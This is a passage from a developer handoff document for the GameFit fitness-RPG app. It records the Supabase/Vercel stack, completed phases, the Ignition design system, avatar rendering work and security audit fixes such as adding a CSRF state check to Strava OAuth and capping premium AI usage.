# GameFit — Handoff / Session Context

> Read this first in any new session. It's the current state of the world,
> not aspirational — update it whenever a phase, checkpoint, or major fact
> changes. `ARCHITECTURE.md` is the older, now-stale planning doc from before
> the Supabase migration; this file supersedes it for "what's true today."

## What GameFit is

A mobile-first fitness app that turns workouts into an RPG: log a workout →
earn XP/coins → keep a streak → level up through ranks (Bronze → Silver →
Gold → Platinum → Apex, each with Roman-numeral sub-ranks) → evolve a
layered SVG avatar (5 classes × 5 tiers) → chat with an AI coach ("Coach G").
Premium (Stripe, AED 29.99/mo or AED 214.99/yr) raises AI coaching to a
fair-use limit of 100 requests a day and adds meal-photo analysis (30 a day).

Founder (the user) is a **non-expert coder** — explain things in plain
English, avoid jargon dumps, keep them informed of tradeoffs rather than
silently deciding for them. They're budget-conscious (free/cheap tiers) and
want branch → PR-style → merge discipline with no scope creep.

## Stack (current, live)

| Layer | Tech | Where |
|---|---|---|
| Frontend | Vite + React 18, Tailwind, Radix/shadcn, framer-motion, recharts, canvas-confetti | `src/` |
| Hosting | Vercel, auto-deploys `main` | https://gamefit-app.vercel.app |
| DB + Auth | Supabase Postgres, RLS + column-level grants, email + Google OAuth | `supabase/migrations/` |
| Server economy logic | Postgres RPCs (`SECURITY DEFINER`) — XP/coins/streaks/badges/purchases never trust the client | `supabase/migrations/20260706120003_functions.sql` |
| Edge Functions (Deno) | `coach-g`, `create-checkout`, `stripe-webhook`, `strava-auth`, `delete-account` | `supabase/functions/` |
| Payments | Stripe subscriptions, AED prices discovered dynamically (no hardcoded price IDs), signature-verified webhook | `supabase/functions/create-checkout`, `stripe-webhook` |
| AI coach | Claude Haiku, called only server-side, 10/mo free cap enforced in DB | `supabase/functions/coach-g` |
| Analytics/monitoring | PostHog + Sentry, both env-key-gated no-ops until keys are added | `src/lib/analytics.js` |
| Native shells | Capacitor 8 (8.4.3 since 2026-11-11), `android/` + `ios/` scaffolded, app id `online.gamefit.app` | `capacitor.config.ts` |

Old Base44 app (`gamefit.online`, repo `muhammet-tm/gamefit-dev`) is still
live and untouched — DNS cutover to this app is a deliberate, not-yet-taken
step (see Next Steps).

## Why the migration happened

The Base44 app trusted the client for XP/coins/streaks/badges — any user
could edit browser state to cheat, and RLS-equivalent protection didn't
exist (any logged-in user could read other users' profiles, including Strava
tokens). Rebuilding the economy server-side needed real DB transactions and
local testing, which Base44 couldn't offer. Decision: migrate to
Supabase + Vercel in a fresh repo, keep Base44 live until this one passes QA.

## Phases completed (all 5 of the original master plan)

1. **Foundation** — Supabase project, schema, RLS, column-level grants,
   economy RPCs, Edge Functions, Stripe webhook, frontend swap off Base44 SDK.
   E2E-tested via `scratchpad/e2e_test.py` (custom Python hitting live REST/
   RPC/Function endpoints) — 27/27 passing after fixing a Postgres
   `array_append` bug (`v_badges || 'text'` doesn't work; must be
   `array_append(v_badges, 'text')` — malformed-array-literal errors on every
   workout log until fixed in `20260707130001_fix_array_append.sql`).
2. **Security hardening** — zod validation (`src/lib/validation.js`), honest
   Premium upsell (routes to real checkout instead of faking an unlock).
3. **Avatar system** — layered SVG, 5 classes × 5 tiers × **2 bodies**,
   `src/components/avatar/`.
   **2026-08-07**: added a genuinely separate female rig (`layers/BaseBodyF.jsx`)
   — narrower ribcage with a waist pinch, hip flare, sports-bra + leggings kit,
   slimmer limbs, softer face (lashes, arched brows, fuller lips, blush). It is
   NOT a reskin. Critical constraint if you touch either rig: **both bodies
   share gear anchors** — deltoid centres (66,78)/(134,78), head box y11-57,
   belt line y128-140 — so all 25 class×tier gear sets fit both without
   duplicated art. Break those anchors and pauldrons/helms/belts float.
   Five feminine hair styles (long, bob, braid, bun, wavy) live in
   `layers/hair.js` alongside the four male ones; styles are per body
   (`HAIR_STYLES_BY_BODY`). **Front-view lesson**: hair in the `back` slot
   below the jaw is completely occluded by the torso and arms — long styles
   must drape in the `front` slot, outside the neck but inside the pauldron
   line (x83/117), or every style renders as an identical cap.
   `avatar_config` is now **v3** (`{version:3, class, body, skin_tone, hair}`);
   `migrate.js` upgrades v1/v2 on next login and takes the profile gender as a
   hint for which body to assign.
   Went through 4 rounds of headless-rendered art review (`@resvg/resvg-js` +
   `react-dom/server`, script now at `scripts/render-avatars.mjs` — **note:
   this file was edited outside this session**, currently a dev tool that
   rasterizes 3 contact sheets: all 25 class×tier combos, a skin/hair matrix,
   and an accessories sheet on Knight T3. If asked to re-review avatar art,
   run `npx tsx scripts/render-avatars.mjs [outDir]` and inspect the PNGs).
   Most recent round added realistic facial features (iris/pupil/catchlight,
   hair-colored eyebrows, lip catchlight, cheekbone/chin shading) and rebuilt
   all 4 hair styles with a `--av-hair-light` highlight variable.
4. **Retention/UX** (Liftoff-inspired) — rank ladder (`src/lib/ranks.js`,
   `RankEmblem.jsx`), monthly streak calendar, real leaderboard backed by
   `get_leaderboard` RPC, workout completion screen with confetti + count-up,
   14-day XP chart, onboarding rework (class picker, weekly-target step).
   **2026-08-07 follow-up**: onboarding expanded to 10 steps at the user's
   request (Base44-parity questionnaire) — step 0 is now a required gender
   pick ("I am..." ♂/♀ cards) that saves `profiles.gender` (Coach G already
   sent gender to Claude but it was always null → "unknown"), syncs the
   avatar's starting hair (female→ponytail, male→short, same rule as the
   legacy config migration), and the integrations step was de-faked: the old
   "Connected ✓" toggles wrote bare strings into `connected_apps` without any
   OAuth (phantom Strava connection on the Avatar screen); now Strava runs
   the real OAuth (profile saved first), others show "Soon". Verified with a
   22/22 Playwright walkthrough (`scripts`-style script, run from repo root
   because Playwright resolves from repo node_modules).
5. **Production readiness + App Store/Play Store compliance** — see below.

## Phase 5 detail: store compliance (most recently shipped, verified live)

**Compliance model**: apps never sell or link to Premium purchases inside
the native shells (Apple 3.1.1 / Google's equivalent digital-goods rule).
People subscribe on the website; Premium unlocks in the apps on login. Same
pattern Netflix/Spotify use to avoid the platform's IAP cut. Implemented via
`src/lib/platform.js` (`hidePurchases = Capacitor.isNativePlatform()`),
applied in `Premium.jsx` and `PremiumModal.jsx`.

Shipped and **verified live on gamefit-app.vercel.app**:
- Real account deletion (`supabase/functions/delete-account`) — cancels
  Stripe sub, wipes storage + DB via cascade, deletes the auth user. Public
  page at `/delete-account` (Google Play requires an in-app path *and* a web
  resource).
- Native Google OAuth via system browser + `online.gamefit.app://` deep link
  (Google blocks OAuth inside embedded webviews — this silently breaks most
  naively-wrapped apps).
- Legal pages `/privacy`, `/terms` — **marked "DRAFT — pending legal
  review"** in `LegalLayout.jsx`; do not represent these as lawyer-reviewed.
- Full PWA (manifest, network-first service worker `public/sw.js`), SEO
  (`robots.txt`, `sitemap.xml`, OG/Twitter meta, JSON-LD).
- Generated brand kit (`scripts/generate-brand-assets.mjs` — lightning-bolt-
  through-dumbbell mark) → all PWA/favicon/OG/Capacitor source images.
- PostHog + Sentry wired through the funnel (Login, Premium, Profile, Coach,
  GameFitContext) — inert until `VITE_POSTHOG_KEY`/`VITE_SENTRY_DSN` are set.
- Capacitor native projects scaffolded (`android/`, `ios/`) with icons/
  splashes generated.
- 12 store screenshots captured via Playwright (`scripts/store-screenshots.mjs`)
  at exact Apple (1290×2796) and Play resolutions, in `store-assets/`.
- Reference docs written: `docs/STORE_SUBMISSION.md` (compliance checklist,
  platform fees, build steps, pre-written listing answers) and
  `LAUNCH_CHECKLIST.md` (numbered owner-action list + honest "known
  limitations" section).

All merged to `main`, pushed, Vercel bundle confirmed deployed
(`index-01qmpXQy.js` at last check), production endpoints spot-checked 200 OK.

## Design system: Ignition (since 2026-09-24; replaced the navy system of 2026-08-14)

The app and the marketing site share one palette and one type system. The
owner chose **Direction A, "Ignition"** from five style directions on a design
canvas; the change plan, gates, rollback and follow-ups are in
`docs/IGNITION_ROLLOUT.md`. History: lime-on-near-black, then navy and gold
(2026-08-14), then Ignition.

**Palette** (`src/index.css`, mirrored in `gamefit-web/src/styles/tokens.css`):

| Token | Dark | Light | Role |
|---|---|---|---|
| `--gf-bg-primary` | `#141416` | `#F4F4F5` | Page ground (charcoal) |
| `--gf-bg-surface` | `#1E1E21` | `#FFFFFF` | Cards |
| `--gf-bg-elevated` | `#28282C` | `#E9E9EC` | Inputs, raised |
| `--gf-text-primary` | `#F5F5F4` | `#141416` | Text |
| `--gf-text-secondary` | `#A1A1AA` | `#52525B` | Muted |
| `--gf-gold` | `#F4B044` | `#F4B044` | XP, rewards, emblems (fills) |
| `--gf-gold-text` | `#F4B044` | `#8A5A06` | Gold **as text** |
| `--gf-ember` | `#FF6B00` | `#EA580C` | Heat: streaks, coins, active tab (fills) |
| `--gf-ember-text` | `#FF6B00` | `#B13A09` | Ember **as text** |
| `--gf-cta-from` / `-to` | `#D92B2B` / `#C8470E` | same | The action gradient, white text |

Rules that are easy to get wrong:

1. **The action gradient is for primary actions only** (`.gf-cta` utility in
   `index.css`; `buttonStyle.primary` in `FormControl.jsx` for inline styles).
   White text is 4.85:1 on the red end and 4.81:1 on the orange end. Never
   use it for a destructive action: errors keep the coral `#E5614A`, so red
   still reads as "act", not "failed". Gold means earned (XP, coins,
   selection chips); the gradient means "do this".
2. **Gold kept its old value on purpose.** The mockups used `#FFC107`; keeping
   `#F4B044` kept the Gold tier and every existing reward usage correct.
   The husky no longer shares it: since the recolor below, its fur is the
   Ignition orange.
3. **Fill tokens are not text tokens.** `--gf-gold` and `--gf-ember` as text
   on the light theme's white are ~1.9:1 and ~3.6:1. Use the `-text` twins.
   The Ignition pass fixed nine places that got this wrong, including the
   active bottom-nav tab.
4. **The surface is the binding ground, not the page.** Tier labels sit on
   `--gf-bg-surface`. Tier ratios on charcoal are recorded in `tiers.js`.
5. **Never fade text to show state.** The streak calendar's future days were
   faded to ~1:1; they now read as empty dashed cells. Axe finds these.

Violet `#7C3AED` is gone entirely. It measured 3.36:1 and failed AA for body
text, which the old `DESIGN.md` already recorded as a known failure. Apex tier
moved from violet to ember as a result. Tier colours live in
`src/components/avatar/tiers.js` and are mirrored in the site's `tokens.css` —
**change both together**.

**Type**: Poppins (400 to 800) for display, UI and body, JetBrains Mono for
figures. The app loads them from Google Fonts; the site self-hosts them via
`@fontsource/poppins` (latin subset) so its CSP and the GDPR posture are
unchanged. Poppins has no 900: `font-black` renders at 800. Site headings are
sentence case (the expanded Archivo capitals are retired).

Old token names (`--gf-green`, `--gf-amber`, `--gf-purple`) survive as aliases
so the swap landed in one commit. They are removed as components migrate.

Contrast is verified against the rendered DOM, not the token values. For
Ignition, an axe color-contrast scan of Home, Leaderboard, Coach and Train in
both themes, plus the workout-complete screen, reported zero failures (the
signed-in screens need the QA login; see "Screenshots and signed-in checks"
in the Phase 12 section). The site runs axe on every route.

Phases 1-5 are shipped and live on both surfaces. **Phase 6 (avatars) is done
on branch `feat/avatars`, not yet merged** — see below.

## Phase 6: avatars (branch `feat/avatars`, 2026-08-14)

The diagnosis came from rendering contact sheets on the grounds the avatars
actually sit on, which is the thing to repeat before touching this again:

```bash
npx tsx scripts/render-avatars.mjs <outDir> --bg=#28282C
```

(Ignition ground; it was `#1A3242` when this phase was written.)

`--bg` matters. The script used to bake `#161A22`, the near-black phase 1
deleted, so every previous art review judged the rigs against a background that
no longer exists. The real grounds are `#1A3242` (AvatarScreen hero), `#112532`
(leaderboard rows, class picker) and `#DFE8EE`/`#FFFFFF` in light theme.

Three things were wrong, and only the first was suspected:

1. **Colour.** Every class's trim was under 1.35:1 on a card and ninja's
   *primary* was 1.05 — invisible. `palettes.js` and the five class art files
   each kept private hex tables that the phase 1 token migration never reached.
   `#9664FF` turned out to be every class's tier-5 aura, not mage's, so all
   five glowed the same violet.
2. **Skin.** Ebony measured 1.18 on a dark card, porcelain 1.13 on a light one.
   Not fixable by recolouring: skin tone is user identity. Solved structurally
   with a contour.
3. **Identity.** Every class put all its headwear at tier 4, so at 46px — the
   size people see each other at — four of five classes were the same picture.

What shipped:

- `CLASS_PALETTES` / `RIG_PALETTES` carry dark and light variants. `classColors(cls, theme)`
  and `rigColors(theme)` resolve them; `avatarCssVars`/`bakeAvatarVars` are
  shared by `<Avatar/>` and the render scripts so the two cannot drift.
- A `text` value per class, because the pickers colour *labels* with it and a
  label answers to 4.5:1, not the 2.2:1 a filled shape needs. Same split as
  `--gf-gold` / `--gf-gold-text`.
- **The contour** (`--av-contour`): a 2.4px stroke with `paint-order: stroke`
  on the silhouette shapes of both rigs. It sits opposite the ground — light on
  dark, dark on light — and that direction is load-bearing. No single line
  colour clears all six tones; it does not need to, because a body reads if the
  tone beats the card OR the line beats both the card and that tone. Invert
  either value and the tones it exists to rescue vanish.
- Class identity at tier 1, material escalating after: warrior bone horns →
  steel helm, mage cowl → hood up, archer feather + cap → cowl, knight mail
  coif → plate helm, ninja band + tails → charged seam + mask. They read as
  spikes / point / diagonal / mass / horizontal. Knight is deliberately the one
  with no spike.
- `cumulativeGear` gained `supersedes`, so a later tier *replaces* a piece
  instead of drawing over it (no bone horn poking out from behind steel).
- `<Avatar interactive/>` (tap/click/Enter) and `revealFromTier` (rank-up gear
  animates in). **The reaction clears on a timer, not only `animationend`** —
  under `prefers-reduced-motion` the rule is `animation: none`, so
  `animationend` never fires and the state would latch on forever after one tap.
- `scripts/check-avatar-contrast.mjs` gates all of it: ground contrast, label
  contrast, pairwise class separation (ΔE > 25), intra-kit separation, and the
  skin/contour disjunction. Exits non-zero. **Run it after any palette edit.**
- `/avatar-gallery` (dev-only route) gained an interaction bench, because both
  behaviours otherwise only exist behind auth.
- `store-assets/` and `gamefit-web/public/screens/` regenerated. Only dashboard,
  avatar and leaderboard changed; the other three are byte-identical, which is
  the expected shape of that diff.

Fixed in passing: the right arm's shadow ran ~7px past the arm (invisible until
the contour drew where the arm ends), and `LevelUpOverlay` announced "Avatar
evolved to Tier N" on any level-up above tier 1 — levelling 7→8 stays inside
tier 4, so it claimed an evolution that had not happened.

Shop accessories were finished in a follow-up: `ITEM_PALETTES` carries both
themes, keyed by item rather than class, because a crown's gems are ruby and
sapphire whoever wears them. Two values are exempt from the contrast floor on
purpose — `highlight` and `rubyDark` are shading painted over another item
colour, never over the card, so the parent shape is what must clear it.

## Phase 7: security, SEO and testing pass (shipped 2026-08-15)

Ran the app against a pre-launch security audit and the "vibecoded site"
checklist. **The marketing site passed almost everything; the app was the one
with gaps**, and they were all at the edge. The DB layer was already excellent
— RLS, column grants, `search_path` on every `SECURITY DEFINER`, folder-scoped
storage, a PII-trimmed leaderboard — because it was deliberately rebuilt. The
HTTP layer had never been touched since the Base44 scaffold.

**Explicitly clean, so it isn't re-audited**: SQL injection (all access via
parameterized RPCs), XSS sinks (zero `dangerouslySetInnerHTML`/`eval`/
`innerHTML`), privilege escalation (`role` is not in the `grant update` column
list, so a user cannot make themselves admin), IDOR, secrets in git history
(both repos), client key exposure (anon key only), password hashing.

What was wrong and is now fixed:

- **No security headers at all** beyond the HSTS `.vercel.app` gets free. Now a
  full set in `vercel.json` plus a CSP. **The CSP is now enforcing** (flipped
  2026-08-25 — it shipped `Report-Only` with no `report-uri`, so it was neither
  blocking nor collecting anything). `script-src 'self'` works because the
  inline SW registration moved to `public/sw-register.js`; keep it out of
  `index.html`.
- **26 npm vulnerabilities (1 critical, 15 high) → 0.** 14 packages nothing
  imported were removed, incl. `react-quill` (XSS with no published fix) and
  `lodash`. `react-router-dom` 6 → 7 (only patched line). `@capacitor/assets`
  removed — it pulled the whole remaining set and the docs already use
  `npx capacitor-assets generate`. `@capacitor/cli` is pinned **exactly**;
  a caret resolves to nightlies carrying advisories.
- **Edge Function CORS was `*`.** Now an allowlist via `withCors()` in
  `helpers.ts`. **It includes the Capacitor origins** (`capacitor://localhost`,
  `https://localhost`) — drop those and the native apps break while the web
  keeps working. `stripe-webhook` has no CORS by design.
- **Meal-photo bucket had no size/MIME limit.** Now 5 MB + an image allowlist
  on the bucket itself, not after download.
- **The free AI cap was raceable** (count, call Anthropic, insert). Now
  `consume_ai_credit()` with a per-user advisory lock, reserved *before* the
  call and refunded if it fails.
- **Every unknown path returned 200 and redirected home.** Now `NotFound.jsx`.
  The old `src/lib/PageNotFound.jsx` was deleted: unwired, pre-redesign
  palette, and it told users *"the AI hasn't implemented this page yet"*.
- **One `<title>` shared by 20 routes, no `<h1>` on the landing screen.**
  `src/lib/RouteMeta.jsx` sets title/description/canonical per route.
- **Every absolute URL was hardcoded to `gamefit.online`, which is unpointed.**
  All now derive from `VITE_SITE_URL` (default: the Vercel alias) — DNS cutover
  is an env var + redeploy. `robots.txt`/`sitemap.xml`/`llms.txt` are generated
  at build time in `vite.config.js`; the static ones were deleted.
- **First load: 1.8 MB in one chunk → 222 KB across 5** (verified live).
  Routes are `React.lazy`. **Charts are deliberately NOT named in
  `manualChunks`**: Vite emits a `modulepreload` for every *named* chunk, so
  naming it pulled 407 KB of recharts onto the splash screen. Check with
  `grep modulepreload dist/index.html`.
- **The splash logo loaded from `media.base44.com`** — the platform being
  migrated off. Now local.
- **Sign-in form had placeholders and no labels**, and the "Sign In" tab and
  "Sign In" submit button were two buttons with the same accessible name.
  Now `aria-label`s and a real tablist.

Site got an FAQ (with `FAQPage` schema) and a generated `llms.txt`.
**Case studies, reviews and local schema were deliberately not added** —
GameFit has no customers yet and no premises, so all three would be fabricated.

### Testing (new — there was none)

`tests/` holds 108 Playwright tests (54 per browser, as of 2026-11-11) over desktop Chrome and mobile Safari, plus
`.github/workflows/ci.yml` running lint, guards, build, `npm audit
--audit-level=moderate` and both browsers on every PR.

Two things not to undo:
- Tests run against the **production build**, not the dev server — the dev
  server doesn't split, generate SEO files, or substitute the site URL.
  `reuseExistingServer: false` for the same reason it's false on the site.
- Several assertions check **content-type and shape, not status**. Both
  `vite preview` and the Vercel SPA rewrite answer any unknown path with
  index.html and a 200, so a 200 is not evidence a file exists. The source-map
  check failed exactly that way while no `.map` file existed at all.

Authenticated journeys **skip** unless `E2E_EMAIL`/`E2E_PASSWORD` are set
(repo secrets), so CI is green on forks. They deliberately don't log workouts —
real writes would pollute the live leaderboard.

## Phase 8: Turnstile captcha (branch `feat/turnstile-captcha`, 2026-08-15)

Closes the last item on the pre-launch security list. Cloudflare Turnstile,
chosen because Supabase supports it natively and the free tier is unmetered.

**Supabase gates six auth endpoints, not one.** The client must attach a token
to every call that reaches `/signup`, `/token?grant_type=password`, `/recover`,
`/resend`, `/otp` and `/magiclink`. It does **not** gate `/verify`. The
authority is the shipped client types, not the docs:
`ResendParams.options.captchaToken` exists, and `VerifyOtpParams`' equivalent is
marked `@deprecated`. Check there before adding or removing a widget.

- `src/components/Turnstile.jsx` renders the widget and exposes an imperative
  `reset()`. **Tokens are single use** — Supabase redeems one when it verifies
  it, so a second submit with the same token fails with "captcha protection:
  request disallowed" rather than the real reason. Every submit handler calls
  `reset()` in `finally`; remove that and one mistyped password soft-locks the
  form. Tokens also expire (~5 min), handled by `expired-callback`.
- The site key is public by design and defaulted in the component;
  `VITE_TURNSTILE_SITE_KEY` overrides it. The secret lives only in Supabase.
- Wired into `Login.jsx` (both modes), `Register.jsx`, `ForgotPassword.jsx`.
  **`Register.jsx` renders two widgets** — the sign-up branch and the OTP
  branch — because `/resend` is gated too and the first widget unmounts when
  the OTP screen appears. They safely share one ref and one token: the branches
  are mutually exclusive, and `handleSubmit`'s `reset()` clears the spent token
  before React renders the second one.
- `vercel.json` CSP gained `challenges.cloudflare.com` in `script-src`,
  `connect-src` and `frame-src`. (The policy is enforcing as of 2026-08-25 —
  see phase 10.)

**Testing.** `playwright.config.js` injects Cloudflare's always-passes test key
`1x00000000000000000000AA` via `webServer.env` (not `VAR=value cmd`, which the
Windows shell that spawns it does not parse). The widget mirrors its state onto
`data-token-ready`, and `waitForCaptcha()` waits on that rather than sleeping.

Two things not to undo:
- **The OTP test skips WebKit deliberately.** Playwright does not intercept
  that cross-origin auth POST in WebKit — verified, not assumed: with an
  identical URL and pattern the handler fires in Chromium and never fires in
  WebKit, so the stub falls through and the call reaches the real project. The
  test also asserts the stub took effect, so if interception ever breaks in
  Chromium too it fails loudly instead of quietly creating accounts.
- **`RouteMeta` publishes `data-route-meta` on `<html>`.** `index.html` ships a
  static `<title>` byte-identical to the one RouteMeta gives `/`, so "non-empty
  title" and "title changed" are both useless as signals that it has run — a
  read landing before React's first commit sees the `/` title on every route.
  The SEO tests wait on that attribute. This race predates the branch (verified
  by stashing) and only surfaced on WebKit, where the gap is widest.

## Phase 9: the husky identity (merged to `main`, shipped 2026-08-19)

The lightning-bolt-through-dumbbell mark is gone from both repos and from the
Hub71 deck. The founder chose a husky mascot and supplied a 1024px reference;
it was redrawn as vector rather than sourced, so it is owned outright — which
matters for an App Store submission where a stock lookalike is someone else's
artwork.

**`src/lib/brand.js` is the only definition.** It holds the mark as shape
descriptors, not as an SVG string, because two consumers need it and must not
drift: `src/components/brand/Logo.jsx` maps them to real JSX elements, and
`scripts/generate-brand-assets.mjs` serialises them for resvg. A string would
have meant `dangerouslySetInnerHTML`, and phase 7 recorded zero such sinks.
`brand/` is **generated**, not vendored — regenerate, never hand-edit.

Five things that are easy to get wrong here:

1. **Gold is two values.** `Wordmark` defaults to `tone="auto"`, painting GAME
   from `currentColor` and FIT from `--gf-gold-text`. Pinning a tone puts
   `#F2F5F7` lettering on the `#EDF2F5` light background at 1.02:1 — invisible.
   `Splash.jsx` is the one legitimate exception and pins `dark`, because it
   paints a literal navy in both themes to match the native splash.
2. **Two mascot rigs, switching at 48px.** The detailed rig's eye catchlights
   are r=5 on a 200-unit grid — 0.4px in a 16px favicon. `<Mascot>` switches on
   `size`; `Logo.astro` on the site mirrors the same threshold. The site's
   header (32px) and footer (36px) both get the simplified rig.
3. **The app icon's navy square is only for the OS.** iOS and Android composite
   against unknown wallpaper. Splash and Login used to show that PNG on screens
   that are already navy, which drew a faint box around the mascot. Both now
   use the bare `Mascot`.
4. **The site is a separate repo with no shared package.** `Logo.astro`
   transcribes the same paths. If the mark changes, regenerate
   `brand/logo-horizontal-on-dark.svg` and carry the data across — do not
   redraw by eye.
5. **`npm run check` in the site catches what `astro build` does not.** The
   build does not typecheck; a bare inferred array literal there failed
   `check` while building fine.

The h1 accessible-name test in `tests/seo.spec.js` gained a third accepted
form — an inline SVG with `role="img"` and `aria-label` — because Splash and
Login now name themselves that way and have no `<img>` or rendered text left.

Fixed in passing: the site's `theme-color` was still `#0D0F14` from before the
palette swap, so mobile browser chrome painted a different navy than the page;
and the site had no `apple-touch-icon`, so "Add to Home Screen" got a
screenshot.

Deck: `deck.template.html` in the Hub71 scratchpad carried the old mark inline
on the cover and closing slides plus the wordmark set in Archivo. All four are
now the drawn identity. PDF is 1.27 MB against Hub71's 10 MB cap, and the
artifact was redeployed to its existing URL.

**2026-09-24: superseded by the Ignition husky** (see Phase 12): orange fur
`#FF6B00` (the dark theme's `--gf-ember`), charcoal linework and goggle frame
(`#141416` / `#1E1E21`), charcoal icon ground. The chin and anchor notes
below still hold; only the colors moved.

**2026-08-19 recolor + sharper chin** (owner-requested): the husky became
gold with deep-navy goggles — `fur: #F4B044` (deliberately the same value as
`--gf-gold`), `frame: #1E3250`; the lenses stay `#A8D9F2` so the pupils
survive — and the chin tapers to a soft point instead of a round arc. The
chin drop is 7 units in the detailed rig but only 4 in the simple one: its
10-unit stroke reaches y199 from an apex of 194, and one unit lower clips
flat against the 200-unit viewBox. Head and muzzle bottom curves must move
together in both rigs or fur peeks out below the white. Native icons were
regenerated with `npx @capacitor/assets@3 generate` **with navy pinned on
all four background flags**, then its two side effects reverted (broken
`public/manifest.json` rewrite, `AndroidManifest.xml` line-ending churn) and
the stray root `icons/` folder deleted — the full recipe is in commit
4c91c80's message. The Hub71 deck was updated the same day: both inline
marks (cover + close) carry the gold identity, and the founding-team slide
gained a full-width "Top 10 selected research" card for the 13th
International Undergraduate Research and Innovation Competition —
owner-stated, recorded with provenance in the scratchpad's FACT_LEDGER.md.
The rebuilt PDF (13 slides, all layout audits clean) replaced the copy in
the owner's Downloads; the artifact redeploy was blocked by the session's
permission mode and may still be pending — check with the owner.

**2026-08-19 hiring plan** (owner's Hub71 advisor asked the deck to show
the founder is not working alone): every document previously said "the
first two hires are engineers", which doubled down on the one discipline
already covered and read as cloning the founder. Replaced with three
hires in three disciplines — senior full-stack engineer (Q1, full-time,
removes bus factor), certified strength & conditioning coach (Q1,
fractional, owns the exercise library and the limits on Coach G's output),
bilingual growth & community lead (Q2, full-time, owns retention) — plus
an explicit deferral of B2B sales until a paid pilot. Slide 9 gained the
plan and moved the advisors to its previously-empty left column; slide 10
gained an AED 150K/60K/40K cash allocation and a runway card. Form answers
q8, q9 and q23 were rewritten to match. **All six answers sit at the form's
200-word ceiling** — adding to one means cutting from it, so re-check with
`wc -w` after any edit. The plan is recorded as a *plan* in the scratchpad
FACT_LEDGER.md, with the headcount arithmetic a reviewer would check.

## Verification commands (run these, don't reason about it)

```bash
npm run verify            # lint + emoji + avatar + unit + build + e2e
npm run test:unit         # Node test runner, ~10 s: the coach adaptation rule
                          # and the retention SQL, which runs the real
                          # migrations in an in-process Postgres (Phase 14)
npm run test:eval         # the coach evaluation harness (eval/), no network,
                          # no key: request fidelity, the rule, parsers, engine
npm run test:e2e          # Playwright, both browsers (builds first, ~5 min)
npm run check:validation  # 137 recorded inputs through the zod form schemas
npm run test:e2e:ui       # same, in the Playwright UI
npm run check:avatar      # ground contrast, label contrast, class separation,
                          # kit separation, skin/contour disjunction
npm run check:emoji       # fails on any emoji in UI source (comments exempt)
npm run check:onboarding  # walks the wizard in a real browser (needs dev server)
npm audit                 # must stay at 0
```

Run the suite against production with:
`E2E_BASE_URL=https://gamefit-app.vercel.app npx playwright test`

`check:onboarding` uses Playwright rather than the in-app browser pane for a
specific reason: onboarding is built on AnimatePresence, and that pane freezes
`requestAnimationFrame` on hidden tabs, so exit animations never complete and
the wizard never advances past step one. Anything animation-gated has to be
checked with Playwright.

## Emoji: all gone (2026-08-14)

The ~109 flagged emoji are removed — 101 in UI plus the gender picker's
U+2642/U+2640 — replaced with lucide-react icons across Onboarding,
AvatarScreen, AccessoryShop, NutritionTab, Coach, Marketplace,
NotificationsPanel and mockData's notification titles.

The reasoning, so it isn't relitigated: an emoji is drawn by the OS, not by us,
so the same screen differed across Android, iOS, Windows and macOS; emoji
cannot be themed, being fixed-colour bitmaps in an app where everything else
answers to the palette; and coverage is not guaranteed, which at `text-3xl` and
`text-5xl` means a very visible tofu box. Shop items and notification rows now
carry a `tint` matching the colour the thing actually renders in, so a card
previews its product. Decorative trailing glyphs in copy were deleted rather
than replaced.

`npm run check:emoji` fails the build if any come back.

Emoji: none left. See the phase 6 section above; `npm run check:emoji` keeps
it that way.

## Phase 10: security audit + remediation (shipped 2026-08-25)

Full review of both surfaces against a pre-launch security checklist, then a
remediation pass. Written up in `docs/SECURITY_AUDIT_2026-08-25.md`, which
carries the per-finding status table — read that before re-auditing anything.

**The DB layer was re-verified by attack, not by reading.** Against production
with the QA account: `role`, `total_xp`, `account_type`, `current_streak` and
`stripe_subscription_id` all rejected `42501`, a control write to `first_name`
returned 204 (so the test discriminates), a select across the whole `profiles`
table returned `Content-Range: 0-0/1`, and `strava_connections` returned 403.
Column grants and RLS do what the migrations claim.

Four code fixes, all merged, deployed and verified live:

1. **Strava OAuth had no CSRF `state`.** The callback exchanged any `code` it
   received and bound it to the logged-in user, so an attacker could run consent
   with their own Strava account and send a victim the callback link to bind it
   to the victim's profile. Now a server-minted `crypto.randomUUID()` state,
   stashed in `sessionStorage` before redirect, refused on mismatch. Google
   OAuth is unaffected — Supabase handles PKCE/state internally.
2. **Premium AI was uncapped.** Free was capped and race-safe; premium had no
   ceiling, so one scripted account could run unbounded Anthropic spend. Now
   100 text + 30 meal-analysis per day. **The key insight to preserve:**
   `consume_ai_credit` counts rows matching an *opaque text key* under an
   advisory lock, so a whole new limit dimension is just a new key format
   (`day:YYYY-MM-DD:text`) — no schema change, no migration. Free keeps its
   `YYYY-MM` key, which matters because `GameFitContext.jsx:89` filters on that
   format to draw the "4 / 10" counter; it renders only for `!isPremium`, so
   premium's `day:` rows never reach it. **Change either key format and check
   that counter.** Credit reservation also moved to *after* all validation — it
   used to charge a credit and then return 400 on a malformed request.
3. **Account deletion erased only the first 100 meal photos.** `list()` was
   called once with `limit: 100`, which is the API's **page size, not a total**.
   Storage objects do **not** cascade from `auth.users` (only Postgres rows do),
   so the remainder outlived the account forever as orphaned personal data — a
   GDPR Art. 17 / PDPL erasure failure. Now pages until empty. **The offset
   deliberately stays at 0**: each pass deletes the page it just listed, so the
   window shifts down rather than the cursor moving up — `offset += PAGE` would
   skip every second page. Verified with 105 real objects: 105 removed across
   2 pages, 0 left.
4. **The marketing site had no `Cross-Origin-Opener-Policy`.** The app has set
   it since phase 7. Added and asserted in the site's `tests/csp.spec.ts`.

**Still open, and all owner dashboard actions** — see the audit doc:
Turnstile is still **off** in production (re-confirmed by junk-credential probe
returning `invalid_credentials`), leaked-password protection is still off,
Web3Forms' domain restriction needs confirming, and the QA account needs
deleting pre-launch. One product decision is flagged: **account deletion
requires no re-authentication** — `confirm: 'DELETE'` is a client-supplied
constant, not a control — which needs a branch for Google-OAuth users who have
no password, so it was flagged rather than decided unilaterally.

## Phase 11: overlay layering + Strava gated (shipped 2026-09-09)

Two owner-reported issues, both merged to `main` and verified on the live
bundle.

**The Sign Out sheet's buttons were unreachable.** `BottomNav` was `z-50` and so
were the Profile bottom sheets, and CSS breaks a z-index tie by DOM order — the
nav renders *after* the sheets in `Profile.jsx`, so it painted over them. This
was not cosmetic: a hit test at the centre of "Cancel" returned a BottomNav tab
button, so tapping Cancel navigated the user to another tab instead of
dismissing the sheet. `Marketplace.jsx` had the identical latent bug.

**The rule to keep: `BottomNav` is `z-30` and everything modal is above it.**
The fix was to lower the nav, not to raise each sheet — z-30 was an unused slot,
